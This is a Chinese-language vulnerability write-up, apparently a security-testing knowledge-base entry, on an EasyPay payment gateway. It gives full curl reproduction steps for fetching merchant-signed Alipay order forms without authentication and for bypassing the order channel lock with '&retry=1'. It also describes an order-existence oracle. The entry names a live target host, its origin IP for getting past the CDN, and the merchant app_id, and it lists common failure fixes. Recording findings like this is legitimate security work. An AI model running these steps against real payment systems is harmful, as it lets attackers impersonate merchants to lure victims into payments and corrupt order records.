# 易支付 /payment/submit 收银台零鉴权回吐真实商户 RSA2 现签支付宝表单 + ?retry=1 整段旁路订单通道锁

## 0. 一句话

`GET /payment/submit?typeid=<T>&trade_no=<19位单号>` 零 Cookie、零会话、零签名，服务端就按单号查库并用**平台真实商户私钥现签**一份支付宝 `alipay.trade.page.pay` 下单表单（app_id / sign_type=RSA2 / 344 字符 sign / notify_url / return_url / biz_content 全量）自动提交；
同一单再追加 `&retry=1`，`submit2.php` 顶部的「该订单已选择支付方式」五条件锁被整段短路，订单通道被**真实改写**（本次 alipay→wxpay）并跳 `/pay/qrcode/<trade_no>/`。
⇒ 匿名者可无限生成指向真实收款商户的合法支付单，并可任意切换支付通道。

## 1. 前置条件与架构判定

- 目标为易支付（彩虹易支付系）**新版 SPA 部署**：
  - `GET /user/` → 200，`<div id="app"></div>` + `/static/assets/index-<hash>.js`（Vue3+Vite 壳）
  - `GET /api.php` → 200 / 27B `{"code":-5,"msg":"No Act!"}`（业务层存活对照）
  - 根目录老模板文件（`gold.php`/`cashier.php`/`paypage/*.php` 等）可能落统一兜底页 —— **不要据此判「无漏洞」**；
    本条入口是无后缀路由 `/payment/submit`，由应用层分发到 `submit2.php` 同一套逻辑。
- 需要一个**存在且未支付**的 19 位 `trade_no`（`YYYYMMDDHHMMSS` + 5 位序列）。零账号自建：
  1. `GET /user/testpay/init`（带同域 `Referer`）→ 200，拿 `csrf_token`（32hex）、占位 `trade_no`、`captcha_open=0`
  2. `POST /user/testpay/submit`（`money=0.01&typeid=1&csrf_token=…`，同一 cookie jar）→ 200/96B，返回 `{"url":"/payment/submit?typeid=1&trade_no=<真单号>"}`
  - 该实例 testpay 的门控细节见 **kb#28635**（「只比较 Referer host」型弱门控）；若首发回 `35B login required`，那是另一种门，见 **kb#28586**。
- **零账号 / 零 Cookie / 零会话 / 零签名 / 零商户密钥**；建单环节唯一门槛是可任意伪造的同域 `Referer` 头。
- 通道铁律：`curl -sk --noproxy '*'` 直连源站。走平台/本机 mitm 代理对本族常见 TLS EOF / CONNECT 502 / 响应体被改写 ⇒ 全阴性假结论。
  前置 CDN 时加 `--resolve <host>:443:<源站IP>` 钉源站。桌面 Chrome UA；串行 ≥3s。
- 边界：只用自建单（0.01 元）；不请求 openapi.alipay.com、不扫码、不付款、不调提现/退款/改单状态、不碰他人订单。

## 2. 复现

```bash
H='https://<epay-spa-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(-sk --noproxy '*' -m 25 -A "$UA" -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/testpay" -H "Origin: $H")
```

### 2.1 自建单（2 发）

```bash
curl "${C[@]}" -c ck.txt "$H/user/testpay/init"
```
→ `200 / 272B`
```json
{"code":200,"msg":"ok","data":{"csrf_token":"<REDACTED 32hex>","trade_no":"20261113013314457","money":1,
 "paytype":[{"id":1,"name":"alipay"},{"id":2,"name":"wxpay"}],"captcha_open":0,"sitename":"..."}}
```
判据三点：`captcha_open=0`（无验证码）、csrf 免费下发、`init` 的 `trade_no` 只是**占位号**。

```bash
curl "${C[@]}" -b ck.txt -c ck.txt \
  --data "money=0.01&typeid=1&csrf_token=<REDACTED 32hex>" "$H/user/testpay/submit"
```
→ `200 / 96B`
```json
{"code":200,"msg":"ok","data":{"url":"\/payment\/submit?typeid=1&trade_no=2026111301331737841"}}
```
判据：返回的单号与 init 占位号不同、由服务端现生成 ⇒ 订单**真实写入订单库**。记 `TN=<该19位单号>`。

### 2.2 决定性一发 —— 零 Cookie 拿真实商户签名表单

```bash
curl -sk --noproxy '*' -A "$UA" "$H/payment/submit?typeid=1&trade_no=$TN" -o pay.html
```
→ `200 / 3538B`（HTML 实体化版本为 `3567B`，md5 `3ddf606ecab76ce9a8e8ed5c5794c421`；差异仅在 `&period;` / `&colon;`，结构判据一致）

```html
<form id='alipaysubmit' name='alipaysubmit' action='https://openapi.alipay.com/gateway.do?charset=UTF-8' method='POST'>
<input type='hidden' name='app_id' value='2019010962813626'/>
<input type='hidden' name='sign_type' value='RSA2'/>
<input type='hidden' name='method' value='alipay.trade.page.pay'/>
<input type='hidden' name='notify_url' value='https://<host>/pay/notify/2026111301331737841/'/>
<input type='hidden' name='return_url' value='https://<host>/pay/return/2026111301331737841/'/>
<input type='hidden' name='biz_content' value='{"out_trade_no":"2026111301331737841","total_amount":0.01,"subject":"支付测试",
  "time_expire":"...","business_params":{"mc_create_trade_ip":"<出口IP>"},"product_code":"FAST_INSTANT_TRADE_PAY"}'/>
<input type='hidden' name='sign' value='<REDACTED，344 字符 base64 RSA2/SHA256>'/>
<script>document.forms['alipaysubmit'].submit();</script>
```

同时可见 `version='1.0'`、`alipay_sdk='alipay-sdk-PHP-4.11.14-ALL'`、`charset='UTF-8'`、`format='json'`、`timestamp`。

**判据（缺一不可）**
1. 存在 `alipaysubmit` 表单本体 —— 不是「跳转中」静态壳，也不是文案；
2. `sign` 长度 344 字符 base64（≈2048bit RSA2/SHA256，base64 解码 256B），且 `total_amount` 与提交的 `money` 一致 ⇒ 由服务端私钥**现签**、金额被签名锁定；
3. `notify_url` / `return_url` / `out_trade_no` 全部指向本单，构造逐单独立 ⇒ 真实渲染而非缓存。

**不要跨实例照抄 app_id**：不同 host 是各自独立的商户号与私钥（本族实测中同一运营的两套 host app_id 也不同），app_id 只能当作「该实例商户面已落地」的旁证。

### 2.3 通道锁基线（2 发）

```bash
curl -sk --noproxy '*' -A "$UA" "$H/payment/submit?typeid=2&trade_no=$TN"
curl -sk --noproxy '*' -A "$UA" "$H/payment/submit?typeid=3&trade_no=$TN"
```
→ 两者均 `200 / 1896B`（md5 `fa10200d9717ba2cbe74bcf74e331609`，逐字节相同）：
「站点提示信息 / 该订单已选择支付方式，如需更换其他支付方式请返回网站重新下单」

判据：通道锁生效，且不同异通道 typeid 无差异。**基线必须用 typeid != 已绑 type**（部分实例对同 type 幂等放行，见 kb#27955）。

### 2.4 retry=1 绕过（2 发，同单同参只多一个查询参数）

```bash
curl -sk --noproxy '*' -A "$UA" "$H/payment/submit?typeid=2&trade_no=$TN&retry=1"
```
→ `200 / 1489B`（md5 随单号变化，本轮实例 `e3286698b0fabce7bb6935f19e4148ac`）
```html
<script>window.location.replace('/pay/qrcode/2026111301331737841/');</script>
```
无 alipay 表单 ⇒ 锁被短路，订单通道被**真实改写为 wxpay** 并进入扫码收银台。

```bash
curl -sk --noproxy '*' -A "$UA" "$H/payment/submit?typeid=3&trade_no=$TN&retry=1"
```
→ `200 / 1841B`（md5 `73e60c6624241ef94a1ec650d79845fa`）「跳转提示 / 当前支付方式无法使用」

判据：这发不是被锁拦（锁的指纹是 1896B），而是落在 `submit2.php` 的 `if(!$submitData) sysmsg('当前支付方式无法使用')` ⇒ 证明 **retry 分支重新执行了完整通道选择逻辑**，只是因为该实例没开通 typeid=3 才失败。

### 2.5 决定性自证 —— 回到不带 retry 的原请求（1 发，必做）

retry 那发只是「跳转页」，容易被解释成「文案差异」。要证明**通道字段真被改写**，用同单再发一次**与 2.2 完全相同的、不带 retry 的请求**：

```bash
curl -sk --noproxy '*' -A "$UA" "$H/payment/submit?typeid=1&trade_no=$TN" -o after.html
# 若之前已执行 2.4 的 retry，这里期望从「回吐 alipaysubmit 表单」翻转为「该订单已选择支付方式」锁页
```

判据：
- 响应由 `3538B/3567B 含 alipaysubmit` → `200 / 1896B`，且与 2.3 锁基线**逐字节相同**（python 比对 `same_as_lock_baseline=True`）、`has_alipaysubmit=False`；
- ⇒ 该单 `type/channel` 已由 alipay 被真实改写为 wxpay，订单-通道绑定被破坏，而非文案差异。
- 注意：retry 是**不可逆**的，一旦发过，该单在已开通该通道时不再能取回 alipay 表单；需要干净样本就用新单重跑 2.1。

### 2.6 阴性对照（1 发）

```bash
curl -sk --noproxy '*' -A "$UA" "$H/payment/submit?typeid=1&trade_no=<本轮现生成的随机不存在19位单号>"
```
→ `200 / 1869B`「站点提示信息 / 该订单号不存在，请返回来源地重新发起请求！」

判据：真实查库渲染，不是固定文案；同时命中档（3538B/3567B）与不存在档（1869B）体积可分 ⇒ 附带一个**零鉴权订单存在性 oracle**（只做点值抽样，禁止区间枚举）。

## 3. 判据矩阵（/payment/submit 路径速查，本实例）

| 观测 | 含义 |
|---|---|
| `200 / 3538B~3567B` 含 `<form id='alipaysubmit'` + 344 字符 sign | **命中**：零鉴权拿到真实商户 RSA2 现签表单（3567B 为 HTML 实体化版本） |
| `200 / 1896B`「该订单已选择支付方式」 | 通道锁生效（订单已绑通道） |
| `200 / 1489B` 含 `window.location.replace('/pay/qrcode/<TN>/')` | **retry 绕过成功**，通道已改写为 wxpay |
| `200 / 1841B`「当前支付方式无法使用」 | retry 已越过锁，但该 typeid 无可用通道 |
| `200 / 1869B`「该订单号不存在」 | 单号未落库 / 已清理（oracle 负侧） |
| 原 alipay 请求在 retry 后退化为 `1896B` 锁页（与锁基线逐字节相同） | **通道已被真实改写**（决定性自证） |
| `200 / 2xxxB` 自定义 404 页（与随机路径逐字节同） | 打错架构（老模板文件不存在），不代表无漏洞 |

> 字节数与 md5 仅对本实例该版本有效，换实例请以**文案 + 源码行为 + 表单结构**为准。

## 4. 源码成因（离线对照，上游 main@a4d0f04）

整树 `grep "payment/submit"` 零命中 ⇒ 该路径由**无后缀路由**分发到 `submit2.php`，两者逐字对应：

```php
// submit2.php L11-14 —— 取单：无 uid / 无商户条件 / $nosession=true / 无 Referer 校验
$trade_no = daddslashes($_GET['trade_no']);
$order = $DB->get_row("SELECT * FROM pre_order WHERE trade_no='$trade_no' LIMIT 1");

// L16-24 —— 锁条件，最后一个子条件就是一票否决位
if($order['type']>0 && $order['channel']>0 && $order['realmoney']>0
   && $order['getmoney']>0 && !isset($_GET['retry'])) {
    // 「该订单已选择支付方式，如需更换其他支付方式请返回网站重新下单」
}

// L74-80 —— retry 分支的写库：WHERE 只剩 trade_no
$DB->update('order',
    ['type'=>$typeid,'channel'=>$channel,'subchannel'=>$subchannel,
     'realmoney'=>$realmoney,'getmoney'=>$getmoney],
    ['trade_no'=>$trade_no]
);
// 非 retry 分支的 WHERE 才带 'channel'=>0（乐观锁）⇒ retry 时无前置条件，整段重写

// 通道解析：Channel::submit2() → getSubmitInfo()（pre_type / pre_group.info）
// 渲染：Plugin::loadForSubmit() → 插件 ::submit() 现场组装 + 私钥签名 HTML
```

即：一个本意只给「用户主动重试」用的查询参数，把「订单已绑通道」的幂等保护变成了可选项，同时把写条件的保护列 `channel=0` 一并去掉。

## 5. 影响与边界

1. **商户凭证面（本条核心）**：零凭据即可拿到平台真实商户的合法签名下单表单。匿名者可无限生成指向真实收款商户口袋的支付单，商品名可自定义（`biz_content.subject` 原样写入），并可挂到任意落地页诱导付款；`notify_url`/`return_url` 仍由平台按单号生成，回调无法被劫持——**所以落点是「冒用商户身份生成合法支付单」，不是「篡改回调」**。
2. **通道完整性破坏（retry）**：绕过「已选通道不可改」的业务锁，改写 `order` 表 `type/channel/subchannel/realmoney/getmoney`，改变订单的实际收单通道与结算费率归属。2.5 的自证把这一条从「疑似」推到「已证」：改写后原请求不再回吐原通道表单。
3. **订单存在性 oracle**：3538B/3567B（在库且未付）vs 1869B（不存在）体积可分。
4. **不夸大的边界**：`channel id / 费率 / 金额` 由服务端按 `money × rate` 重算，用户只能在已开通的 typeid 里选，**不能任意指定金额或费率**（同版本参数边界见 kb#27883）；两轮均**未验证到账**，故不定 critical，也不写「可任意改价 / 可提现」。

## 6. 常见失败原因

1. **走了代理**：TLS EOF / 502 / 响应被改写 → 全读成阴性。必须 `--noproxy '*'`；前置 CDN 时 `--resolve` 钉源站。
2. **拿 init 的占位 `trade_no` 打收银台**：必然「该订单号不存在」（1869B）。真单号只能是 `submit` 返回的那个。
3. **csrf 复用 / 跨 jar**：`csrf_token` 与会话、时效绑定，重放旧 token 回 `37B CSRF TOKEN ERROR`；必须同一 jar 内先 `init` 现取。
4. **`retry=1` 位置错**：必须是查询串最外层参数（`&retry=1`）。放 POST body、写成 `retry=true/false`、或首参 `?retry=1&typeid=…` 被前置归一化吃掉，都不生效 —— 判据是回显是否从 1896B 翻转。
5. **锁基线用了同 type**：部分实例对「typeid == 已绑 type 且不带 retry」幂等放行（返回跳转页而非锁提示），会把「锁不存在」误判出来。基线一定用异通道。
6. **忘了 2.5 的自证**：只看到 retry 跳转页就下结论，容易被质疑「只是文案/跳转差异」；必须回头重发不带 retry 的原请求，确认它已退化为锁页。
7. **在同一个单上反复 retry 后想取回原通道表单**：改写不可逆，用新单重跑。
8. **订单已支付 / 已过期**：走别的分支，先自建一笔未付单。
9. **打的是老模板**：老模板的同一机制入口是根目录 `/submit2.php`（kb#27883），SPA 部署这里是 `/payment/submit`；两者判据字节不同，别互抄。
10. **把「跳转中」当成已拿到表单**：只 3515B 且无 `alipaysubmit`/`sign` 的响应**不构成**商户凭证面证据（kb#28635 就停在这一步），必须验到表单字段与 sign 长度。

## 7. 与既有条目的关系（首发怎么分流）

- **kb#28635**（同目标 pay.clygen.com）：讲**怎么零 Cookie 走到 `/payment/submit`**（Referer 弱门控 → 匿名建单 → success oracle），终止于 3515B「跳转中」HTML，**没有取到表单**。本条补的是收银台渲染层的实证（3538B/3567B 完整签名表单）与 retry/lock/不存在三态字节判据。两条互为前后段，不互相覆盖。
- **kb#27883**（另一实例，老模板 `/submit2.php`）：同一 retry 旁路的源码级分析与参数边界（channel/费率不可指定）。本条是 SPA 部署 `/payment/submit` 路径上的实例判据，机制同源、入口与字节不同。
- **kb#27955**（另一实例）：retry 旁路的判据差异三则（锁语义多一维 / CDN 使 md5 失效 / test.php 404）——换实例时优先读它。
- **kb#28586**（另一实例）：登录门整体缺失型 `/user/testpay`，以及「success 三态 oracle」的判据；本条不重复。
- **kb#28505**（同族）：`/user/testpay/submit` 的 `money` 无服务端校验；本条只用 0.01 元点值，不重复金额侧结论。

## 8. 实例证据

### 8.1 第一轮（2026-11-12 17:33 GMT，task#218 / finding_id=3146，8 发）

- 目标：易支付 SPA 部署实例，源站直连（CF 前置，`--resolve` 钉源站），零账号零 Cookie，串行 3s。
- ① `init` → 200/272B，`csrf_token=<REDACTED>`、占位 `trade_no=20261113013314457`、`captcha_open=0`
- ② `submit(money=0.01&typeid=1)` → 200/96B，真单号 `2026111301331737841`
- ③ 零 Cookie `GET /payment/submit?typeid=1&trade_no=<TN>` → 200/3538B/md5 `f843feaf6f391ce46182f164aae14d62`，app_id=`2019010962813626`、`sign_type=RSA2`、344 字符 sign（值不入库）
- ④ `typeid=2` 与 `typeid=3` → 均 200/1896B/md5 `fa10200d9717ba2cbe74bcf74e331609`「该订单已选择支付方式」
- ⑤ `typeid=2&retry=1` → 200/1489B/md5 `daf7816ce5652d3cb0de62a11df3f7e8`，跳 `/pay/qrcode/<TN>/`；`typeid=3&retry=1` → 200/1841B/md5 `73e60c6624241ef94a1ec650d79845fa`「当前支付方式无法使用」
- ⑥ 不存在单号 `209912312359594872` → 200/1869B「该订单号不存在…」（该发的 md5 在原始记录中被污染，不可作判据，以体积+文案为准）
- 离线源码：`submit2.php` L11-14 / L16-24 / L74-80（见 §4），整树 grep `payment/submit` 零命中
- 预算：8/12 发；仅自建 1 单；未请求 openapi.alipay.com、未扫码、未调提现/退款/改单状态、未碰他人订单

### 8.2 第二轮独立复验（2026-11-12 18:05 GMT，task#211 / finding_id=3166，6 发）

- 目标：同一实例 pay.clygen.com（源站 209.236.112.246），`curl -sk --noproxy '*' --resolve pay.clygen.com:443:209.236.112.246` 直连，零 Cookie，串行 ≥3s，仅 1 笔 0.01 元自建单。
- ① `init` → 200/272B，占位 `trade_no=20261113020518297`、`captcha_open=0`
- ② `submit(money=0.01&typeid=1)` → 200/96B，真单号 `2026111302053864715`
- ③ 零 Cookie `GET /payment/submit?typeid=1&trade_no=<TN>` → 200/**3567B**/md5 `3ddf606ecab76ce9a8e8ed5c5794c421`，`app_id=2019010962813626`、`sign_type=RSA2`、`method=alipay.trade.page.pay`、`notify_url=/pay/notify/<TN>/`、`biz_content total_amount=0.01 subject=支付测试`、sign 344 字符 base64 解码 256B（RSA2 现签）
  - 与 8.1 的 3538B 差 29B，差异仅为 HTML 实体化（`&period;` / `&colon;`），结构判据一致
- ④ 锁基线 `typeid=2` → 200/1896B/md5 `fa10200d9717ba2cbe74bcf74e331609`（与 8.1 逐字节相同）
- ⑤ `typeid=2&retry=1` → 200/1489B/md5 `e3286698b0fabce7bb6935f19e4148ac`，正文 `window.location.replace('/pay/qrcode/2026111302053864715/')`，无 alipaysubmit、无锁文案
- ⑥ **决定性自证**：再发与③完全相同、不带 retry 的 `typeid=1` 请求 → 200/1896B/md5 `fa10200d9717ba2cbe74bcf74e331609`，`same_as_lock_baseline=True`、`has_alipaysubmit=False` ⇒ 该单通道已由 alipay 真实改写为 wxpay
- 未过平台采集代理（`--noproxy '*'`），无 traffic ID 可绑；以上命令与回显即证据；未请求 openapi.alipay.com、未扫码/付款/退款/提现、未提交表单、未碰他人订单、未枚举单号区间

## 9. 证伪条件

若以下任一成立，则本条结论不成立：
1. `/payment/submit` 在三个 typeid 下均返回**不含 `alipaysubmit` 表单**的静态页（无 app_id/sign/biz_content）；
2. `&retry=1` 不改变通道表现（仍是 1896B 锁提示，或无通道跳转）；
3. 表单中的 `sign` 不是逐单变化、或长度/结构不符合 RSA2（可能是前端拼接的假表单）；
4. retry 后重发原不带 retry 的请求，仍能拿到原通道的签名表单（说明并未真正写库，只是响应分支差异）。

两轮实测四点全部被推翻：表单存在且含 344 字符现签、retry 使 1896B→1489B 并改写为 `/pay/qrcode/` 跳转、`typeid=3&retry=1` 落到「当前支付方式无法使用」证明通道选择逻辑被重新执行、且第二轮用第 4 条自证确认写库不可逆。